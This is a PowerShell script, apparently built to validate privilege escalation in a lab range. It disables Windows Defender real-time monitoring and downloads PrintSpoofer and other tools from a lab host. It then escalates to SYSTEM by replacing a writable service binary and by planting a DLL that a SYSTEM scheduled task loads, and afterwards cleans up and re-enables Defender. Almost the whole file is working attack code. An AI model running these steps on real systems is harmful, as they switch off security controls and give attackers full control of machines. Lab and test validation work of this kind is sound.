$ErrorActionPreference = 'Continue'
$rtp0 = $null
try { $rtp0 = (Get-MpComputerStatus).RealTimeProtectionEnabled } catch {}
Write-Output ("RTP_start=" + $rtp0)
try { Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue } catch {}
Start-Sleep -Seconds 1
$tmp = 'C:\Windows\Temp\crteamer-dl'
New-Item -ItemType Directory -Force -Path $tmp | Out-Null
$base = 'http://files.lab.local'
foreach ($f in 'PrintSpoofer64.exe','svc_imp.exe','helper_test.dll') {
    try { Invoke-WebRequest -Uri "$base/$f" -OutFile (Join-Path $tmp $f) -UseBasicParsing -TimeoutSec 15 -ErrorAction Stop; Write-Output "DOWNLOAD_OK $f" }
    catch { Write-Output ("DOWNLOAD_ERR " + $f + " : " + $_.Exception.Message) }
}

# --- VulnImpSvc -> LocalService -> PrintSpoofer -> SYSTEM ---
Copy-Item "$tmp\PrintSpoofer64.exe" 'C:\ProgramData\VulnImpSvc\ps.exe' -Force -ErrorAction SilentlyContinue
Copy-Item "$tmp\svc_imp.exe" 'C:\ProgramData\VulnImpSvc\svc.exe' -Force -ErrorAction SilentlyContinue
Remove-Item 'C:\Users\Public\imp_whoami.txt','C:\Users\Public\imp_system.txt' -Force -ErrorAction SilentlyContinue
Start-Process -FilePath 'C:\Windows\System32\sc.exe' -ArgumentList 'start','VulnImpSvc' -WindowStyle Hidden | Out-Null
Start-Sleep -Seconds 12
Start-Process -FilePath 'C:\Windows\System32\sc.exe' -ArgumentList 'stop','VulnImpSvc' -WindowStyle Hidden | Out-Null
Start-Sleep -Seconds 2
Write-Output ("imp_whoami_exists=" + (Test-Path 'C:\Users\Public\imp_whoami.txt'))
if (Test-Path 'C:\Users\Public\imp_whoami.txt') { Write-Output ("WHOMAI: " + ((Get-Content 'C:\Users\Public\imp_whoami.txt' -TotalCount 4) -join ' | ')) }
Write-Output ("imp_system_exists=" + (Test-Path 'C:\Users\Public\imp_system.txt'))
if (Test-Path 'C:\Users\Public\imp_system.txt') {
    Write-Output ("SYSTEM_CONTENT: " + ((Get-Content 'C:\Users\Public\imp_system.txt' -TotalCount 2) -join ' | '))
    $acl = Get-Acl 'C:\Users\Public\imp_system.txt'
    Write-Output ("SYSTEM_OWNER: " + $acl.Owner)
}
# restore default dummy service binary and remove helper ps.exe
Copy-Item 'C:\Windows\System32\cmd.exe' 'C:\ProgramData\VulnImpSvc\svc.exe' -Force -ErrorAction SilentlyContinue
Remove-Item 'C:\ProgramData\VulnImpSvc\ps.exe' -Force -ErrorAction SilentlyContinue

# --- VulnDllTask -> SYSTEM loads helper.dll from writable working dir ---
Copy-Item "$tmp\helper_test.dll" 'C:\ProgramData\VulnDll\helper.dll' -Force -ErrorAction SilentlyContinue
Remove-Item 'C:\Users\Public\dll_executed.txt' -Force -ErrorAction SilentlyContinue
Start-ScheduledTask -TaskName 'VulnDllTask' -ErrorAction SilentlyContinue
Start-Sleep -Seconds 10
Write-Output ("dll_executed_exists=" + (Test-Path 'C:\Users\Public\dll_executed.txt'))
if (Test-Path 'C:\Users\Public\dll_executed.txt') {
    Write-Output ("DLL_CONTENT: " + ((Get-Content 'C:\Users\Public\dll_executed.txt' -TotalCount 2) -join ' | '))
    Write-Output ("DLL_OWNER: " + (Get-Acl 'C:\Users\Public\dll_executed.txt').Owner)
}
Remove-Item 'C:\ProgramData\VulnDll\helper.dll' -Force -ErrorAction SilentlyContinue
Remove-Item $tmp -Recurse -Force -ErrorAction SilentlyContinue

# restore Defender
try { Set-MpPreference -DisableRealtimeMonitoring $false -ErrorAction SilentlyContinue } catch {}
Start-Sleep -Seconds 1
try { Write-Output ("RTP_end=" + (Get-MpComputerStatus).RealTimeProtectionEnabled) } catch {}
Write-Output "===PRIVESC_VALIDATE_DONE==="
